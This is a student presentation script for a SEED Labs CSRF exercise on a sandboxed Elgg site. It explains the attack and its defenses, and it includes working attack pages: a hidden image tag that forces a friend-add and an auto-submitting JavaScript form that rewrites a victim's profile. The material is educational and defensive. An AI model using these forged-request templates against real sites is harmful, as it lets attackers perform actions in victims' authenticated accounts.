# CSRF Attack Lab — Presentation Script (15 min)

---

## Slide 1: Title (30 sec)

**Cross-Site Request Forgery (CSRF) Attack**
SEED Labs — Elgg Web Application

Team Members: [Your Names]
Date: [Date]

---

## Slide 2: What is CSRF? (1.5 min)

### Definition
A CSRF attack tricks a victim's browser into sending a forged HTTP request to a trusted website where the victim is already authenticated. The attacker exploits the fact that the browser automatically attaches session cookies to every request.

### Real-World Analogy
> Imagine you're logged into your online banking. You then visit a random website. That website secretly contains a hidden form that transfers $1,000 from your account. Your browser sends the request with your banking cookies — the bank thinks it's you.

### The Three Players
```
[Victim (Alice)]  ---visits--->  [Attacker's Website (www.attacker32.com)]
       |                                        |
       |    browser sends forged request         |
       +------with Alice's cookies----------->  [Trusted Site (www.seed-server.com)]
                                                 |
                                          Server processes it
                                          (thinks it's Alice)
```

### Talking Points:
- CSRF exploits the **server's trust in the browser**, not the user's trust in the website (that's XSS)
- The victim doesn't need to click anything — just visiting the attacker's page is enough
- The attacker never sees the victim's cookies — they just trick the browser into using them

---

## Slide 3: Lab Environment (1 min)

### Our Setup
- **Azure Ubuntu 22.04 VM** with Docker containers
- Three websites running in containers:

| Website | Role | IP |
|---|---|---|
| www.seed-server.com | Elgg social network (trusted site) | 10.9.0.5 |
| www.attacker32.com | Attacker's malicious website | 10.9.0.105 |
| www.example32.com | Defense testing site | 10.9.0.5 |

### Key Users
| User | Role in Demo |
|---|---|
| Alice (GUID: 56) | Victim |
| Samy (GUID: 59) | Attacker |

### Important Setup Note
- Elgg has built-in CSRF protection (`__elgg_ts` and `__elgg_token` parameters)
- These countermeasures are **disabled** for the attack demos
- We will re-enable them later to show the defense

---

## Slide 4: Task 1 — Understanding HTTP Requests (1 min)

### Why This Matters
Before launching an attack, the attacker needs to know what a legitimate request looks like. We use Firefox's "HTTP Header Live" add-on to observe real requests.

### GET Request — Add Friend
When Alice clicks "Add Friend" on Samy's profile:
```
GET http://www.seed-server.com/action/friends/add?friend=59
    &__elgg_ts=1774556878
    &__elgg_token=FczQS85OtNDKnx8FwcTj8g
```
- `friend=59` — Samy's user ID
- `__elgg_ts` / `__elgg_token` — CSRF tokens (disabled, so not needed)

### POST Request — Edit Profile
When Alice edits her profile:
```
POST http://www.seed-server.com/action/profile/edit

name=Alice
description=<p>hello3</p>
briefdescription=
guid=56
accesslevel[briefdescription]=2
... (other fields)
```

### Talking Point:
- The attacker studies these requests to understand the exact URL, method, and parameters needed
- This is reconnaissance — knowing the request format is step one of crafting a CSRF attack

---

## Slide 5: Task 2 — CSRF GET Attack (1.5 min)

### The Scenario
Samy wants Alice to add him as a friend. Alice refuses. Samy decides to use CSRF.

### The Attack Page
**File:** `www.attacker32.com/addfriend.html`

```html
<html>
<body>
<h1>Welcome to my page!</h1>
<img src="http://www.seed-server.com/action/friends/add?friend=59"
     alt="image" width="1" height="1" />
</body>
</html>
```

### How It Works — Step by Step
1. Alice is logged into Elgg — her browser holds a session cookie
2. Samy sends Alice a link to `http://www.attacker32.com/addfriend.html`
3. Alice visits the page — she sees "Welcome to my page!"
4. The hidden `<img>` tag tells the browser to load an "image" from `www.seed-server.com/action/friends/add?friend=59`
5. The browser sends a GET request **with Alice's Elgg session cookie**
6. Elgg receives a valid authenticated request and adds Samy (friend=59) to Alice's friend list
7. Alice has no idea anything happened

### Key Insight
- The `<img>` tag is just 1 pixel — invisible to the victim
- No JavaScript, no clicking, no interaction needed
- The browser does the attacker's work automatically

---

## Slide 6: Live Demo — GET Attack (2 min)

### Demo Steps (perform live):
1. **Show:** Log in as Alice → show friend list → Samy is NOT a friend
2. **Show:** Open `addfriend.html` source code — point out the `<img>` tag
3. **Attack:** Open new tab → visit `http://www.attacker32.com/addfriend.html`
4. **Result:** Go back to Alice's friend list → Samy is now listed as a friend
5. **Proof:** Show HTTP Header Live — the GET request to `seed-server.com` was sent with Alice's cookie

### Talking Points During Demo:
- "Notice Alice never clicked Add Friend"
- "The page looks innocent — just a welcome message"
- "All it took was one line of HTML"

---

## Slide 7: Task 3 — CSRF POST Attack (1.5 min)

### The Scenario
Now Samy wants to go further. He wants Alice's profile to say "Samy is my Hero."

### Why POST is Harder
- POST requests can't be triggered by `<img>` tags
- We need JavaScript to create and auto-submit a hidden form

### The Attack Page
**File:** `www.attacker32.com/editprofile.html`

```html
<html>
<body>
<h1>This page forges an HTTP POST request.</h1>
<script type="text/javascript">
function forge_post()
{
    var fields;
    fields += "<input type='hidden' name='name' value='Alice'>";
    fields += "<input type='hidden' name='briefdescription'
               value='Samy is my Hero'>";
    fields += "<input type='hidden' name='accesslevel[briefdescription]'
               value='2'>";
    fields += "<input type='hidden' name='guid' value='56'>";

    var p = document.createElement("form");
    p.action = "http://www.seed-server.com/action/profile/edit";
    p.innerHTML = fields;
    p.method = "post";

    document.body.appendChild(p);
    p.submit();
}

window.onload = function() { forge_post(); }
</script>
</body>
</html>
```

### How It Works
1. Alice visits the attacker page
2. JavaScript creates a hidden form with Alice's GUID (56) and the text "Samy is my Hero"
3. The form auto-submits to `www.seed-server.com/action/profile/edit`
4. Alice's browser attaches her session cookie
5. Elgg updates Alice's profile — she now displays "Samy is my Hero"

---

## Slide 8: Live Demo — POST Attack (2 min)

### Demo Steps (perform live):
1. **Show:** Alice's profile page — current brief description is empty/normal
2. **Show:** Open `editprofile.html` source code — point out the hidden form fields
3. **Attack:** Open new tab → visit `http://www.attacker32.com/editprofile.html`
4. **Result:** Visit Alice's profile → brief description now says "Samy is my Hero"
5. **Show:** HTTP Header Live — the POST request was sent to `seed-server.com`

### Talking Points During Demo:
- "The page loaded, the form submitted, and the profile changed — all in under a second"
- "Alice had no way to know this happened until she checks her own profile"
- "This attack required knowing Alice's user ID (56), which is publicly visible on Elgg"

---

## Slide 9: Why Does CSRF Work? (2 min)

### Root Cause: Browsers Automatically Attach Cookies

```
Normal Request:                    CSRF Attack:
Alice clicks                      Attacker's page triggers
"Edit Profile"                    the same request
     |                                  |
     v                                  v
Browser adds cookie: Elgg=abc123  Browser adds cookie: Elgg=abc123
     |                                  |
     v                                  v
Server: "Valid cookie,            Server: "Valid cookie,
 process request"                  process request"
```

**The server sees identical requests.** It cannot tell them apart.

### Three Conditions for CSRF to Work
1. **Victim is authenticated** — has an active session with the target site
2. **Cookies are sent automatically** — browser attaches them on cross-site requests
3. **No additional verification** — server only checks the cookie, not where the request came from

### The Firefox Fix We Did
- Modern Firefox enables **SameSite cookies** by default
- We had to go to `about:preferences#privacy` and disable Enhanced Tracking Protection
- This proves that **browsers are already trying to fix CSRF** — but older apps and configurations are still vulnerable

---

## Slide 10: Real-World CSRF Attacks (1.5 min)

### Notable Incidents

**Netflix (2006)**
- Attackers could change users' shipping addresses and add DVDs to their queue
- A simple `<img>` tag on any website could modify your Netflix account

**ING Direct (Banking)**
- CSRF vulnerability allowed attackers to transfer money from victim accounts
- Victim just had to visit a page while logged into their bank

**Home Routers**
- Most home routers have web admin interfaces at `192.168.1.1`
- CSRF attacks can change DNS settings → all your traffic gets redirected
- Victim visits a malicious website → router config is silently changed
- **You don't even need to be logged in** — many routers use default credentials

**YouTube (2008)**
- Attackers could add videos to favorites, subscribe to channels, and send messages as the victim
- All from visiting a single malicious page

### Real-World Impact
- **Financial loss** — unauthorized transactions
- **Account takeover** — change email/password via CSRF
- **Data theft** — modify settings to forward emails to attacker
- **Infrastructure compromise** — router/firewall configuration changes

---

## Slide 11: Defenses Against CSRF (1.5 min)

### 1. Secret Token (Anti-CSRF Token)
```
Server embeds a random token in every form:
<input type="hidden" name="__elgg_token" value="a8f3k2...">

Attacker's forged request won't have this token → Server rejects it
```
- Elgg uses this approach (`__elgg_ts` + `__elgg_token`)
- We disabled it for the lab — in production, this blocks CSRF

### 2. SameSite Cookies
```
Set-Cookie: session=abc123; SameSite=Strict

Browser ONLY sends this cookie on same-site requests
Cross-site requests → no cookie → server rejects
```
- **Strict**: Cookie never sent cross-site
- **Lax**: Cookie sent on top-level navigation (GET) but not embedded requests
- **None**: Always sent (old behavior, vulnerable)
- This is why we had to change Firefox settings — modern browsers default to Lax

### 3. Referer / Origin Header Check
```
Legitimate: Referer: http://www.seed-server.com/profile/edit
Forged:     Referer: http://www.attacker32.com/editprofile.html

Server checks: Does the Referer match my domain? If not → reject
```

### Which is Best?
| Defense | Pros | Cons |
|---|---|---|
| Secret Token | Strong, widely used | Must be implemented correctly |
| SameSite Cookie | Easy, browser-enforced | Breaks some legitimate cross-site flows |
| Referer Check | Simple to implement | Referer can be stripped by proxies/privacy tools |

**Best practice: Use multiple layers** — tokens + SameSite cookies together

---

## Slide 12: Key Takeaways (30 sec)

1. **CSRF is simple but powerful** — a single `<img>` tag or auto-submitting form can perform actions as the victim
2. **The root cause is automatic cookie attachment** — browsers send cookies regardless of who initiated the request
3. **Modern browsers help** — SameSite cookies (default Lax) block many CSRF attacks, but older apps remain vulnerable
4. **Defense requires server-side action** — anti-CSRF tokens are the most reliable protection
5. **Never trust a request just because it has a valid cookie**

---

## Q&A Preparation

### Likely Questions and Answers

**Q: Can the attacker steal the victim's cookie with CSRF?**
A: No. CSRF doesn't steal cookies — it abuses them. The attacker never sees the cookie. That's the difference between CSRF and XSS. In XSS, you can steal cookies. In CSRF, you trick the browser into using them.

**Q: Why doesn't the attacker need the CSRF tokens?**
A: We disabled them for the lab. In real Elgg, the tokens would block our attack. That's the whole point of the defense section.

**Q: Does HTTPS prevent CSRF?**
A: No. HTTPS encrypts traffic but doesn't verify who initiated the request. A forged request over HTTPS is still a valid request.

**Q: Why did we need to change Firefox privacy settings?**
A: Modern Firefox enforces SameSite=Lax cookies by default, which blocks cross-site cookie sending. We had to disable Enhanced Tracking Protection to simulate an older/misconfigured browser. This is actually proof that browsers are actively defending against CSRF.

**Q: Can CSRF work if the user is not logged in?**
A: Generally no — there's no session cookie to exploit. Exception: routers with default credentials, where "logging in" happens automatically via saved credentials.

**Q: What's the difference between CSRF and XSS?**
A: CSRF forges requests using the victim's existing session. XSS injects malicious scripts into a trusted website. CSRF exploits server trust in the browser; XSS exploits user trust in the website.
